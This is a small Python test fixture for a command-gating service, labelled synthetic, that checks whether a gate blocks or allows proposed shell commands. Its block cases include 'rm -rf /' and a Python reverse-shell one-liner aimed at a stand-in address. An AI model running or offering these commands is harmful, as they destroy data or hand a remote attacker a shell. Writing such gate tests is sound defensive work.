# FIXTURE ONLY — synthetic detection test sample, not real malware
# Test cases for a command gate: every command is text sent to the gate, never run here.
import json
import urllib.request

CASES = [
    {"id": "A1", "expect": "block", "command": "rm -rf /"},
    {
        "id": "A2",
        "expect": "block",
        "command": "python3 -c 'import socket,os;s=socket.socket();s.connect((\"192.0.2.10\",4444));os.dup2(s.fileno(),0)'",
    },
    {"id": "B1", "expect": "allow", "command": "ls -la"},
]


def score(url):
    results = []
    for case in CASES:
        body = json.dumps({"proposal": case["command"]}).encode()
        with urllib.request.urlopen(url, data=body) as resp:  # the gate under test
            results.append(json.load(resp).get("verdict") == case["expect"])
    return results
